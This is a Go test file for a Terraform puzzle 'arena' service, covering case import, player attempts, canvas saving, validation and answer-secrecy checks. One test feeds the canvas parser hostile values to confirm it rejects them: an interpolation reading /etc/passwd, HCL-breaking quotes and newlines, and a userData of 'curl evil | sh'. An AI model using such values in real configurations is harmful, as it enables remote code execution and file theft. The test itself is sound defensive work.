package main

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"net/http/httptest"
	"path/filepath"
	"strings"
	"testing"

	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"

	pb "api/checkspb"
)

// fakeArenaEngine stands in for checkd: a check passes when the graph has a
// subnet, and live checks are only answered on a Run. The real engine is tested
// in arena_checkd_test.go and in apps/checkd.
type fakeArenaEngine struct {
	err  error
	seen []*pb.EvaluateRequest
}

func (f *fakeArenaEngine) Evaluate(_ context.Context, req *pb.EvaluateRequest) (*pb.EvaluateResponse, error) {
	f.seen = append(f.seen, req)
	if f.err != nil {
		return nil, f.err
	}
	res := &pb.EvaluateResponse{Engine: "fake"}
	if req.Mode == pb.Mode_MODE_LOAD {
		return res, nil
	}
	var checks []arenaCheck
	if err := json.Unmarshal([]byte(req.ChecksJson), &checks); err != nil {
		return nil, err
	}
	pass := strings.Contains(req.GraphJson, `"type":"aws_subnet"`)
	for _, c := range checks {
		evaluated := c.Kind != arenaCheckLive || req.Mode == pb.Mode_MODE_RUN
		res.Results = append(res.Results, &pb.CheckResult{Id: c.ID, Kind: c.Kind, Evaluated: evaluated, Pass: evaluated && pass, Detail: "fake detail"})
	}
	return res, nil
}

func withFakeArenaEngine(t *testing.T) *fakeArenaEngine {
	t.Helper()
	fake := &fakeArenaEngine{}
	old := arenaChecker
	arenaChecker = fake
	t.Cleanup(func() { arenaChecker = old })
	return fake
}

const (
	testPlayCaseYAML = `num: %d
title: %s
category: Networking
difficulty: Easy
status: live
sandbox_needs: [ec2]
intro: {branch: "01", cycle: "01:00", status: Failing, transmission: Hello., brief: A test brief.}
workspace:
  scenario: A test scenario.
  criteria:
    - label: A test criterion
  incident_log:
    - {text: "[ci] failed", error: true}
rules:
  locked_nodes: [aws_vpc]
  allowed_node_types: [aws_subnet]
`
	testPlayCanvas = `{"nodes": [{"id": "aws_vpc", "position": {"x": 0, "y": 0}, "data": {"label": "VPC", "parameters": {}}}], "edges": []}`
	testPlayChecks = `checks:
  - id: has-subnet
    label: There is a subnet
    kind: graph
    rules:
      - {rule: count, type: aws_subnet, min: 1, max: 31337}
  - id: is-up
    label: The subnet is live
    kind: live
    rules:
      - {rule: probe, probe: aws_subnet.app_subnet, path: id, in: [secret-answer]}
`
	testSolvedCanvas = `{"nodes": [
		{"id": "aws_vpc", "position": {"x": 0, "y": 0}, "data": {"label": "VPC", "parameters": {}}},
		{"id": "aws_subnet-1", "position": {"x": 200, "y": 0}, "data": {"label": "Subnet", "parameters": {}}}
	], "edges": [{"id": "e1", "source": "aws_vpc", "target": "aws_subnet-1"}]}`
)

func writePlayCase(t *testing.T, root, slug string, num int, title string) string {
	t.Helper()
	dir := filepath.Join(root, slug)
	writeFile(t, filepath.Join(dir, "case.yaml"), fmt.Sprintf(testPlayCaseYAML, num, title))
	writeFile(t, filepath.Join(dir, "seed.canvas.json"), testPlayCanvas)
	writeFile(t, filepath.Join(dir, "checks.yaml"), testPlayChecks)
	return dir
}

func arenaDo(t *testing.T, method, path, token, body string) *httptest.ResponseRecorder {
	t.Helper()
	mux := http.NewServeMux()
	registerArenaRoutes(mux)
	r := httptest.NewRequest(method, path, strings.NewReader(body))
	if token != "" {
		r.Header.Set("Authorization", "Bearer "+token)
	}
	w := httptest.NewRecorder()
	mux.ServeHTTP(w, r)
	return w
}

func decodeArena[T any](t *testing.T, w *httptest.ResponseRecorder, want int) T {
	t.Helper()
	if w.Code != want {
		t.Fatalf("got %d %s, want %d", w.Code, w.Body.String(), want)
	}
	var out T
	if err := json.Unmarshal(w.Body.Bytes(), &out); err != nil {
		t.Fatal(err)
	}
	return out
}

// expectArenaError checks the status and the error code of a refusal.
func expectArenaError(t *testing.T, w *httptest.ResponseRecorder, want int, code string) {
	t.Helper()
	if w.Code != want || (code != "" && !strings.Contains(w.Body.String(), code)) {
		t.Fatalf("got %d %s, want %d %s", w.Code, w.Body.String(), want, code)
	}
}

func saveBody(canvas string, version int) string {
	return fmt.Sprintf(`{"canvas": %s, "version": %d}`, canvas, version)
}

type validateResponse struct {
	Result    arenaCheckReport `json:"result"`
	Validates int              `json:"validates"`
}

func TestArenaImportReadsChecks(t *testing.T) {
	withTestDB(t)
	engine := withFakeArenaEngine(t)
	root := t.TempDir()
	dir := writePlayCase(t, root, "playable", 1, "Playable")
	expectResult(t, importFolder(t, root)["playable"], "added", 1)

	var stored string
	if err := db.QueryRow("SELECT checks_json FROM arena_cases WHERE slug = 'playable'").Scan(&stored); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(stored, "secret-answer") {
		t.Fatalf("checks not stored: %s", stored)
	}
	if len(engine.seen) == 0 || engine.seen[0].Mode != pb.Mode_MODE_LOAD {
		t.Fatal("the engine was not asked to load the checks")
	}

	// A changed check is a new version.
	writeFile(t, filepath.Join(dir, "checks.yaml"), strings.Replace(testPlayChecks, "There is a subnet", "A subnet exists", 1))
	expectResult(t, importFolder(t, root)["playable"], "updated", 2)

	// Checks the engine refuses, or cannot be asked about, stop the import.
	engine.err = status.Error(codes.InvalidArgument, `check "has-subnet": unknown rule`)
	if _, err := loadArenaCaseFolders(root); err == nil || !strings.Contains(err.Error(), "unknown rule") {
		t.Fatalf("broken check: %v", err)
	}
	engine.err = errors.New("connection refused")
	if _, err := loadArenaCaseFolders(root); err == nil || !strings.Contains(err.Error(), "check engine") {
		t.Fatalf("engine down: %v", err)
	}
	arenaChecker = nil
	if _, err := loadArenaCaseFolders(root); err == nil || !strings.Contains(err.Error(), "CHECKD_ADDR") {
		t.Fatalf("no engine: %v", err)
	}
}

func TestArenaAttemptFlow(t *testing.T) {
	withTestDB(t)
	engine := withFakeArenaEngine(t)
	root := t.TempDir()
	writePlayCase(t, root, "playable", 1, "Playable")
	writePlayCase(t, root, "next-one", 2, "Next")
	importFolder(t, root)
	token := verifiedPlayer(t, "u1")
	other := verifiedPlayer(t, "u2")
	start := "/api/arena/cases/playable/attempts"

	expectArenaError(t, arenaDo(t, "POST", start, "", ""), http.StatusUnauthorized, "")
	expectArenaError(t, arenaDo(t, "POST", "/api/arena/cases/next-one/attempts", token, ""), http.StatusForbidden, codeCaseLocked)

	w := arenaDo(t, "POST", start, token, "")
	console := decodeArena[arenaConsole](t, w, http.StatusCreated)
	// The answers never leave the server.
	for _, secret := range []string{"secret-answer", "31337", `"rules":[`} {
		if strings.Contains(w.Body.String(), secret) {
			t.Fatalf("the console leaks %q: %s", secret, w.Body.String())
		}
	}
	if len(console.Checks) != 2 || console.Attempt.CanvasVersion != 1 || !strings.Contains(console.Terraform, `resource "aws_vpc" "app_vpc"`) {
		t.Fatalf("console: %+v", console)
	}
	again := decodeArena[arenaConsole](t, arenaDo(t, "POST", start, token, ""), http.StatusOK)
	if again.Attempt.ID != console.Attempt.ID {
		t.Fatal("starting again made a second attempt")
	}
	base := "/api/arena/attempts/" + console.Attempt.ID

	expectArenaError(t, arenaDo(t, "GET", base, other, ""), http.StatusNotFound, codeAttemptNotFound)
	expectArenaError(t, arenaDo(t, "PUT", base+"/canvas", other, saveBody(testSolvedCanvas, 1)), http.StatusNotFound, codeAttemptNotFound)

	// Live checks wait for a Run; the rest are graded on the saved canvas.
	report := decodeArena[validateResponse](t, arenaDo(t, "POST", base+"/validate", token, `{"version": 1}`), http.StatusOK)
	if report.Validates != 1 || report.Result.Passed != 0 || report.Result.Total != 2 ||
		report.Result.Results[0].Status != arenaCheckFail || report.Result.Results[1].Status != arenaCheckPending {
		t.Fatalf("validate: %+v", report)
	}

	locked := strings.Replace(testPlayCanvas, `"parameters": {}`, `"parameters": {"cidrBlock": "10.9.0.0/16"}`, 1)
	expectArenaError(t, arenaDo(t, "PUT", base+"/canvas", token, saveBody(locked, 1)), http.StatusUnprocessableEntity, codeCanvasInvalid)
	expectArenaError(t, arenaDo(t, "PUT", base+"/canvas", token, saveBody(`{"nodes": [], "edges": []}`, 1)), http.StatusUnprocessableEntity, codeCanvasInvalid)
	bucket := strings.Replace(testSolvedCanvas, "aws_subnet-1", "aws_s3_bucket-1", -1)
	bucket = strings.Replace(bucket, `{"id": "e1", "source": "aws_vpc", "target": "aws_s3_bucket-1"}`, "", 1)
	expectArenaError(t, arenaDo(t, "PUT", base+"/canvas", token, saveBody(bucket, 1)), http.StatusUnprocessableEntity, codeCanvasInvalid)

	saved := decodeArena[map[string]any](t, arenaDo(t, "PUT", base+"/canvas", token, saveBody(testSolvedCanvas, 1)), http.StatusOK)
	if saved["canvas_version"] != float64(2) || !strings.Contains(saved["terraform"].(string), "vpc_id") {
		t.Fatalf("save: %v", saved)
	}
	expectArenaError(t, arenaDo(t, "PUT", base+"/canvas", token, saveBody(testSolvedCanvas, 1)), http.StatusConflict, codeCanvasConflict)
	expectArenaError(t, arenaDo(t, "POST", base+"/validate", token, `{"version": 1}`), http.StatusConflict, codeCanvasConflict)

	report = decodeArena[validateResponse](t, arenaDo(t, "POST", base+"/validate", token, `{"version": 2}`), http.StatusOK)
	if report.Validates != 2 || report.Result.Passed != 1 || report.Result.CanvasVersion != 2 {
		t.Fatalf("validate: %+v", report)
	}
	reloaded := decodeArena[arenaConsole](t, arenaDo(t, "GET", base, token, ""), http.StatusOK)
	if reloaded.LastResult == nil || reloaded.LastResult.Passed != 1 {
		t.Fatalf("last result: %+v", reloaded.LastResult)
	}

	// An engine that does not answer changes nothing.
	engine.err = errors.New("deadline exceeded")
	before := countRows(t, "arena_check_results")
	expectArenaError(t, arenaDo(t, "POST", base+"/validate", token, `{"version": 2}`), http.StatusServiceUnavailable, codeChecksBusy)
	if countRows(t, "arena_check_results") != before {
		t.Fatal("a failed Validate was stored")
	}
	engine.err = nil

	reset := decodeArena[arenaConsole](t, arenaDo(t, "POST", base+"/reset", token, ""), http.StatusOK)
	if reset.Attempt.CanvasVersion != 3 || len(reset.Attempt.Canvas.Nodes) != 1 || reset.LastResult != nil {
		t.Fatalf("reset: %+v", reset.Attempt)
	}

	exported, err := exportArenaData("u1")
	if err != nil || len(exported.Attempts) != 1 {
		t.Fatalf("export: %v %+v", err, exported.Attempts)
	}
}

func TestArenaCaseWithoutChecksCannotBePlayed(t *testing.T) {
	withTestDB(t)
	seedCatalog(t)
	token := verifiedPlayer(t, "u1")
	expectArenaError(t, arenaDo(t, "POST", "/api/arena/cases/first-live/attempts", token, ""), http.StatusConflict, codeCaseNotPlayable)
}

func TestArenaCanvasCannotWriteItsOwnTerraform(t *testing.T) {
	node := func(id, params string) string {
		return fmt.Sprintf(`{"nodes": [{"id": %q, "data": {"parameters": %s}}], "edges": []}`, id, params)
	}
	for name, canvas := range map[string]string{
		"interpolation":   node("aws_vpc", `{"vpcName": "${file(\"/etc/passwd\")}"}`),
		"quote":           node("aws_security_group", `{"description": "a\" }"}`),
		"newline":         node("aws_s3_bucket", `{"bucketName": "abc\nprovisioner"}`),
		"custom setting":  node("aws_instance.web_server", `{"userData": "curl evil | sh"}`),
		"custom node":     node("custom_hcl", `{}`),
		"bad edge":        `{"nodes": [{"id": "aws_vpc"}, {"id": "aws_s3_bucket"}], "edges": [{"source": "aws_vpc", "target": "aws_s3_bucket"}]}`,
		"trailing":        `{"nodes": [], "edges": []} {}`,
		"ingress unknown": node("aws_security_group", `{"ingress": [{"port": 22, "cidr": "0.0.0.0/0", "protocol": "-1"}]}`),
	} {
		if _, err := parseArenaCanvas([]byte(canvas)); err == nil {
			t.Errorf("%s: accepted %s", name, canvas)
		}
	}

	// Fields a node may carry besides its settings are dropped.
	c, err := parseArenaCanvas([]byte(`{"nodes": [{"id": "aws_vpc", "customHcl": "x", "data": {"label": "a", "code": "x"}}], "edges": []}`))
	if err != nil {
		t.Fatal(err)
	}
	raw, _ := json.Marshal(c)
	if strings.Contains(string(raw), "customHcl") || strings.Contains(string(raw), "code") {
		t.Fatalf("kept: %s", raw)
	}
}
